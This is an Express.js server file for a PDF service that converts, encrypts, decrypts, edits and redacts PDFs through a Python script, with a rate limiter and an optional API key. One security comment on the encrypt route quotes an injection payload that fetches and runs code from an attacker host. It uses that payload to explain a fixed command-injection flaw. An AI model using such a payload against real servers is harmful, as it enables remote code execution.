'use strict';
const express     = require('express');
const multer      = require('multer');
const { execFile } = require('child_process');
const { friendlyError } = require('./friendly-error');
const fs          = require('fs');
const path        = require('path');
const os          = require('os');

const app    = express();
const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 100 * 1024 * 1024 } });

// ── CORS — set manually on EVERY response ──────────────────────────────────
// Render's proxy strips cors() middleware headers on error responses (502 etc).
// Hardcoding headers in a global middleware is the only reliable fix.
const ALLOWED_ORIGINS = [
  'https://tonymcsauce.github.io',
  'http://localhost:3000',
  'http://localhost:5500',
  'http://127.0.0.1:5500',
];

function setCors(req, res) {
  const origin  = req.headers.origin;
  const allowed = !origin || ALLOWED_ORIGINS.includes(origin);
  res.set('Access-Control-Allow-Origin',   allowed ? (origin || '*') : 'null');
  res.set('Access-Control-Allow-Methods',  'GET, POST, OPTIONS');
  res.set('Access-Control-Allow-Headers',  'Content-Type, Accept, X-Requested-With, X-API-Key');
  res.set('Access-Control-Expose-Headers', 'Content-Disposition');
  res.set('Vary', 'Origin');
}

app.options('*', (req, res) => {
  setCors(req, res);
  res.set('Access-Control-Max-Age', '86400');
  res.sendStatus(200);
});

app.use((req, res, next) => { setCors(req, res); next(); });
app.use(express.json());

// ── OPTIONAL SHARED-SECRET GATE ─────────────────────────────────────────────
// Honesty about what this is and isn't: this is NOT real authentication.
// It ships in the frontend's script.js, so anyone who opens dev tools and
// reads the source can find it. What it DOES do is stop the casual,
// automated abuse that shows up the moment a URL is discoverable — bots
// scanning for open endpoints, scripts hammering /convert. If this server
// ever handles documents on behalf of other real people (not just you),
// this needs to be replaced with per-user tokens issued after a real login,
// not a constant baked into client-side code.
//
// To enable: set API_KEY in Render's environment variables, then set the
// same value as API_KEY in the frontend's script.js. Leave both unset to
// disable this check entirely (useful for local testing).
const API_KEY = process.env.API_KEY || null;
function checkApiKey(req, res, next) {
  if (!API_KEY) return next(); // disabled — no key configured
  const provided = req.get('X-API-Key');
  if (provided !== API_KEY) {
    return res.status(401).json({ ok: false, error: 'Missing or invalid API key.' });
  }
  next();
}

// ── RATE LIMITING ────────────────────────────────────────────────────────
// Basic in-memory sliding-window limiter, per client IP. Honest caveats:
// state lives in process memory, so it resets on every deploy/restart, and
// won't be shared across multiple server instances if this ever scales
// beyond one. For a single free-tier Render instance this is a real and
// useful backstop against one bad actor burning your compute quota — just
// not a substitute for a proper limiter (e.g. Redis-backed) at real scale.
const RATE_LIMIT_WINDOW_MS = 60 * 1000; // 1 minute
const RATE_LIMIT_MAX       = 20;        // max requests per window per IP
const hits = new Map(); // ip -> [timestamps]

function rateLimit(req, res, next) {
  const ip  = req.headers['x-forwarded-for']?.split(',')[0].trim() || req.socket.remoteAddress || 'unknown';
  const now = Date.now();
  const arr = (hits.get(ip) || []).filter(t => now - t < RATE_LIMIT_WINDOW_MS);
  arr.push(now);
  hits.set(ip, arr);

  if (arr.length > RATE_LIMIT_MAX) {
    return res.status(429).json({ ok: false, error: 'Too many requests — please slow down and try again shortly.' });
  }
  next();
}

setInterval(() => {
  const now = Date.now();
  for (const [ip, arr] of hits) {
    const fresh = arr.filter(t => now - t < RATE_LIMIT_WINDOW_MS);
    if (fresh.length) hits.set(ip, fresh); else hits.delete(ip);
  }
}, RATE_LIMIT_WINDOW_MS).unref();

// ── Helpers ───────────────────────────────────────────────────────────────
function cleanup(dir) {
  try { fs.rmSync(dir, { recursive: true, force: true }); } catch (_) {}
}

// When the browser hangs up before the answer is sent (the person pressed Cancel, or closed the
// tab), stop the job straight away. Otherwise it keeps running for minutes on a small machine
// and slows down the next person. Set job.child to the process once it has started.
function abandonGuard(res, heartbeat, tmpDir) {
  const job = { child: null };
  res.on('close', () => {
    if (res.writableEnded) return;                                  // the answer was sent: nothing to stop
    clearInterval(heartbeat);
    if (job.child && job.child.exitCode === null) job.child.kill('SIGKILL');
    cleanup(tmpDir);
    console.log('[cancel] the browser left, so the job was stopped');
  });
  return job;
}

const MIME = {
  docx: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
  xlsx: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
  pptx: 'application/vnd.openxmlformats-officedocument.presentationml.presentation',
};

// ── Streaming converter ───────────────────────────────────────────────────
// Render free tier kills idle connections after ~25s.
// Fix: open a chunked stream immediately and send a space byte every 5s
// while Python converts. This keeps Render's proxy from issuing a 502.
// Response is a single JSON object at the end containing base64 file data.
function convertWithKeepAlive(req, res, type, ext) {
  if (!req.file) {
    return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  }
  if (req.file.mimetype !== 'application/pdf') {
    return res.status(400).json({ ok: false, error: 'PDF files only.' });
  }

  const tmpDir  = fs.mkdtempSync(path.join(os.tmpdir(), `pdf${type}-`));
  const inFile  = path.join(tmpDir, 'input.pdf');
  const outFile = path.join(tmpDir, `output.${ext}`);

  console.log(`[${type}] ${req.file.originalname} (${(req.file.size / 1024).toFixed(1)} KB)`);
  fs.writeFileSync(inFile, req.file.buffer);

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();

  const heartbeat = setInterval(() => {
    try { res.write(' '); } catch (_) { clearInterval(heartbeat); }
  }, 5000);

  // SECURITY: execFile with an argv array — never a shell string. `type`
  // is always one of 'word'/'excel'/'pptx' (chosen by our own route, never
  // user input), and inFile/outFile are paths we generated ourselves, but
  // execFile is the correct tool regardless: no shell is invoked at all,
  // so there is nothing here for a shell metacharacter to exploit.
  const scriptPath = path.join(__dirname, 'convert.py');
  console.log(`[exec] python3 ${scriptPath} ${type} ${inFile} ${outFile}`);

  const guard = abandonGuard(res, heartbeat, tmpDir);
  guard.child = execFile('python3', [scriptPath, type, inFile, outFile], { timeout: 180000, maxBuffer: 10 * 1024 * 1024 }, (err, stdout, stderr) => {
    clearInterval(heartbeat);
    if (stdout) console.log(`[stdout] ${stdout}`);
    if (stderr) console.log(`[stderr] ${stderr}`);

    if (err || !fs.existsSync(outFile)) {
      console.error(`[error] ${stderr?.trim() || err?.message || 'Conversion failed'}`);   // full detail stays in the log
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: friendlyError(stderr, err) }));
      return;
    }

    try {
      const fileBytes = fs.readFileSync(outFile);
      const rawName   = Buffer.from(req.file.originalname, 'latin1').toString('utf8');
      const safeName  = rawName.replace(/\.pdf$/i, `.${ext}`);
      cleanup(tmpDir);

      const payload = JSON.stringify({
        ok:       true,
        filename: safeName,
        mime:     MIME[ext],
        data:     fileBytes.toString('base64'),
      });
      res.end(payload);
      console.log(`[done] ${safeName} (${(fileBytes.length / 1024).toFixed(1)} KB)`);
    } catch (readErr) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: readErr.message }));
    }
  });
}

// ── Routes ────────────────────────────────────────────────────────────────
app.get('/', (req, res) => {
  res.json({ status: 'ok', service: 'PDF Studio Server', version: '3.1.0' });
});

app.get('/ping', (req, res) => {
  res.json({ ok: true, ts: Date.now() });
});

app.post('/convert/word',  checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  convertWithKeepAlive(req, res, 'word', 'docx');
});

app.post('/convert/excel', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  convertWithKeepAlive(req, res, 'excel', 'xlsx');
});

app.post('/convert/pptx', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  convertWithKeepAlive(req, res, 'pptx', 'pptx');
});

// ── Encrypt PDF (add password) ─────────────────────────────────────────────
app.post('/encrypt', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  if (req.file.mimetype !== 'application/pdf') return res.status(400).json({ ok: false, error: 'PDF files only.' });

  const userPwd  = (req.body.userPassword  || '').trim();
  const ownerPwd = (req.body.ownerPassword || userPwd).trim();
  if (!userPwd) return res.status(400).json({ ok: false, error: 'User password required.' });

  const tmpDir  = fs.mkdtempSync(path.join(os.tmpdir(), 'pdfenc-'));
  const inFile  = path.join(tmpDir, 'input.pdf');
  const outFile = path.join(tmpDir, 'encrypted.pdf');
  fs.writeFileSync(inFile, req.file.buffer);

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();

  const heartbeat = setInterval(() => {
    try { res.write(' '); } catch (_) { clearInterval(heartbeat); }
  }, 5000);

  // SECURITY FIX: previously this built a shell command string with
  // JSON.stringify()'d passwords spliced in, which only escapes for
  // JS/JSON — NOT for a shell. A password like `$(curl evil.com|sh)`
  // would have been interpreted by /bin/sh and executed on the server.
  // execFile with an argv array never invokes a shell at all, so the
  // password is always passed as a single literal argument, however
  // strange its contents, with zero risk of command injection.
  const scriptPath = path.join(__dirname, 'convert.py');

  const guard = abandonGuard(res, heartbeat, tmpDir);
  guard.child = execFile('python3', [scriptPath, 'encrypt', inFile, outFile, userPwd, ownerPwd], { timeout: 60000 }, (err, stdout, stderr) => {
    clearInterval(heartbeat);
    if (err || !fs.existsSync(outFile)) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: stderr?.trim() || err?.message || 'Encryption failed' }));
      return;
    }
    try {
      const fileBytes = fs.readFileSync(outFile);
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: true, data: fileBytes.toString('base64'), filename: 'protected.pdf', mime: 'application/pdf' }));
    } catch (e) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: e.message }));
    }
  });
});

// ── Decrypt PDF (remove password) ───────────────────────────────────────────
app.post('/decrypt', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  if (req.file.mimetype !== 'application/pdf') return res.status(400).json({ ok: false, error: 'PDF files only.' });

  // Try the password exactly as typed first (it may really start or end with a space), then without edge spaces
  // (files protected through PDF Studio were saved that way).
  const typedPwd = String(req.body.password || '');
  const candidates = typedPwd !== typedPwd.trim() ? [typedPwd, typedPwd.trim()] : [typedPwd];

  const tmpDir  = fs.mkdtempSync(path.join(os.tmpdir(), 'pdfdec-'));
  const inFile  = path.join(tmpDir, 'input.pdf');
  const outFile = path.join(tmpDir, 'decrypted.pdf');
  fs.writeFileSync(inFile, req.file.buffer);

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();

  const heartbeat = setInterval(() => {
    try { res.write(' '); } catch (_) { clearInterval(heartbeat); }
  }, 5000);

  // Same fix as /encrypt — execFile, argv array, no shell involved.
  const scriptPath = path.join(__dirname, 'convert.py');

  const guard = abandonGuard(res, heartbeat, tmpDir);
  const tryDecrypt = (i) => guard.child = execFile('python3', [scriptPath, 'decrypt', inFile, outFile, candidates[i]], { timeout: 60000 }, (err, stdout, stderr) => {
    const failed = err || !fs.existsSync(outFile);
    const msg = stderr?.trim() || err?.message || 'Decryption failed';
    if (failed && /incorrect password/i.test(msg) && i + 1 < candidates.length) return tryDecrypt(i + 1);
    clearInterval(heartbeat);
    if (failed) {
      cleanup(tmpDir);
      const isBadPwd = /incorrect password/i.test(msg);
      res.end(JSON.stringify({ ok: false, error: isBadPwd ? 'Incorrect password.' : msg }));
      return;
    }
    try {
      const fileBytes = fs.readFileSync(outFile);
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: true, data: fileBytes.toString('base64'), filename: 'unlocked.pdf', mime: 'application/pdf' }));
    } catch (e) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: e.message }));
    }
  });
  tryDecrypt(0);
});

// ── Extract text spans (Edit Text — step 1: find what's clickable) ─────────
app.post('/edit-text/extract', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  if (req.file.mimetype !== 'application/pdf') return res.status(400).json({ ok: false, error: 'PDF files only.' });

  const tmpDir  = fs.mkdtempSync(path.join(os.tmpdir(), 'pdfextract-'));
  const inFile  = path.join(tmpDir, 'input.pdf');
  const outFile = path.join(tmpDir, 'spans.json');
  fs.writeFileSync(inFile, req.file.buffer);

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();
  const heartbeat = setInterval(() => { try { res.write(' '); } catch (_) { clearInterval(heartbeat); } }, 5000);

  const scriptPath = path.join(__dirname, 'convert.py');
  const guard = abandonGuard(res, heartbeat, tmpDir);
  guard.child = execFile('python3', [scriptPath, 'extract-text', inFile, outFile], { timeout: 60000 }, (err, stdout, stderr) => {
    clearInterval(heartbeat);
    if (err || !fs.existsSync(outFile)) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: stderr?.trim() || err?.message || 'Text extraction failed' }));
      return;
    }
    try {
      const spansJson = fs.readFileSync(outFile, 'utf-8');
      cleanup(tmpDir);
      // spansJson is already a JSON object ({"pages":[...]}) — splice it
      // straight into the response rather than double-encoding it as a string.
      res.end(`{"ok":true,"result":${spansJson}}`);
    } catch (e) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: e.message }));
    }
  });
});

// ── Apply text edits (Edit Text — step 2: genuinely remove old text, draw new) ──
app.post('/edit-text/apply', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  if (req.file.mimetype !== 'application/pdf') return res.status(400).json({ ok: false, error: 'PDF files only.' });

  let edits;
  try { edits = JSON.parse(req.body.edits || '[]'); }
  catch (_) { return res.status(400).json({ ok: false, error: 'Invalid edits payload.' }); }

  const tmpDir    = fs.mkdtempSync(path.join(os.tmpdir(), 'pdfedit-'));
  const inFile    = path.join(tmpDir, 'input.pdf');
  const outFile   = path.join(tmpDir, 'output.pdf');
  const editsFile = path.join(tmpDir, 'edits.json');
  fs.writeFileSync(inFile, req.file.buffer);
  fs.writeFileSync(editsFile, JSON.stringify(edits));

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();
  const heartbeat = setInterval(() => { try { res.write(' '); } catch (_) { clearInterval(heartbeat); } }, 5000);

  const scriptPath = path.join(__dirname, 'convert.py');
  const guard = abandonGuard(res, heartbeat, tmpDir);
  guard.child = execFile('python3', [scriptPath, 'apply-text-edits', inFile, outFile, editsFile], { timeout: 120000 }, (err, stdout, stderr) => {
    clearInterval(heartbeat);
    if (err || !fs.existsSync(outFile)) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: stderr?.trim() || err?.message || 'Text edit failed' }));
      return;
    }
    try {
      const fileBytes = fs.readFileSync(outFile);
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: true, data: fileBytes.toString('base64'), filename: 'edited.pdf', mime: 'application/pdf' }));
    } catch (e) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: e.message }));
    }
  });
});

// ── Redact (TRUE removal, not a painted box — see convert.py's redact_apply) ──
app.post('/redact/apply', checkApiKey, rateLimit, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  if (req.file.mimetype !== 'application/pdf') return res.status(400).json({ ok: false, error: 'PDF files only.' });

  let redactions;
  try { redactions = JSON.parse(req.body.redactions || '[]'); }
  catch (_) { return res.status(400).json({ ok: false, error: 'Invalid redactions payload.' }); }

  const tmpDir  = fs.mkdtempSync(path.join(os.tmpdir(), 'pdfredact-'));
  const inFile  = path.join(tmpDir, 'input.pdf');
  const outFile = path.join(tmpDir, 'output.pdf');
  const redFile = path.join(tmpDir, 'redactions.json');
  fs.writeFileSync(inFile, req.file.buffer);
  fs.writeFileSync(redFile, JSON.stringify(redactions));

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();
  const heartbeat = setInterval(() => { try { res.write(' '); } catch (_) { clearInterval(heartbeat); } }, 5000);

  const scriptPath = path.join(__dirname, 'convert.py');
  const guard = abandonGuard(res, heartbeat, tmpDir);
  guard.child = execFile('python3', [scriptPath, 'redact', inFile, outFile, redFile], { timeout: 120000 }, (err, stdout, stderr) => {
    clearInterval(heartbeat);
    if (err || !fs.existsSync(outFile)) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: stderr?.trim() || err?.message || 'Redaction failed' }));
      return;
    }
    try {
      const fileBytes = fs.readFileSync(outFile);
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: true, data: fileBytes.toString('base64'), filename: 'redacted.pdf', mime: 'application/pdf' }));
    } catch (e) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: e.message }));
    }
  });
});

// ── Edit PDF (the workspace): find editable lines, then apply edits and redactions ──
// One helper for both routes. `mode` is 'edit-lines' or 'edit-apply', chosen by our own route, never by the caller.
function runEditJob(req, res, mode) {
  if (!req.file) return res.status(400).json({ ok: false, error: 'No file uploaded.' });
  if (req.file.mimetype !== 'application/pdf') return res.status(400).json({ ok: false, error: 'PDF files only.' });

  const apply = mode === 'edit-apply';
  let job = null;
  if (apply) {
    try {
      const edits = JSON.parse(req.body.edits || '[]'), redactions = JSON.parse(req.body.redactions || '[]');
      if (!Array.isArray(edits) || !Array.isArray(redactions)) throw new Error('not lists');
      job = { edits, redactions };
    } catch (_) { return res.status(400).json({ ok: false, error: 'Invalid edits or redactions payload.' }); }
  }

  const tmpDir  = fs.mkdtempSync(path.join(os.tmpdir(), 'pdfeditjob-'));
  const inFile  = path.join(tmpDir, 'input.pdf');
  const outFile = path.join(tmpDir, apply ? 'output.pdf' : 'lines.json');
  fs.writeFileSync(inFile, req.file.buffer);
  const args = [path.join(__dirname, 'convert.py'), mode, inFile, outFile];
  if (apply) { const jobFile = path.join(tmpDir, 'job.json'); fs.writeFileSync(jobFile, JSON.stringify(job)); args.push(jobFile); }

  res.setHeader('Content-Type', 'application/json; charset=utf-8');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('X-Accel-Buffering', 'no');
  res.setHeader('Cache-Control', 'no-cache');
  res.flushHeaders();
  const heartbeat = setInterval(() => { try { res.write(' '); } catch (_) { clearInterval(heartbeat); } }, 5000);

  const guard = abandonGuard(res, heartbeat, tmpDir);
  guard.child = execFile('python3', args, { timeout: apply ? 120000 : 60000, maxBuffer: 10 * 1024 * 1024 }, (err, stdout, stderr) => {
    clearInterval(heartbeat);
    if (err || !fs.existsSync(outFile)) {
      console.error(`[${mode}] ${stderr?.trim() || err?.message || 'failed'}`);
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: friendlyError(stderr, err) }));
      return;
    }
    try {
      if (!apply) {
        const lines = fs.readFileSync(outFile, 'utf-8');
        cleanup(tmpDir);
        res.end(`{"ok":true,"result":${lines}}`);                 // already a JSON object, so it is spliced in, not double encoded
      } else {
        const bytes = fs.readFileSync(outFile), report = fs.readFileSync(outFile + '.report.json', 'utf-8');
        cleanup(tmpDir);
        res.end(`{"ok":true,"filename":"edited.pdf","mime":"application/pdf","data":"${bytes.toString('base64')}","report":${report}}`);
      }
    } catch (e) {
      cleanup(tmpDir);
      res.end(JSON.stringify({ ok: false, error: e.message }));
    }
  });
}
app.post('/edit-pdf/lines', checkApiKey, rateLimit, upload.single('file'), (req, res) => runEditJob(req, res, 'edit-lines'));
app.post('/edit-pdf/apply', checkApiKey, rateLimit, upload.single('file'), (req, res) => runEditJob(req, res, 'edit-apply'));

// ── Start ─────────────────────────────────────────────────────────────────
const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`PDF Studio Server v3.1 running on port ${PORT}${API_KEY ? ' (API key required)' : ' (no API key set — open access)'}`);
});
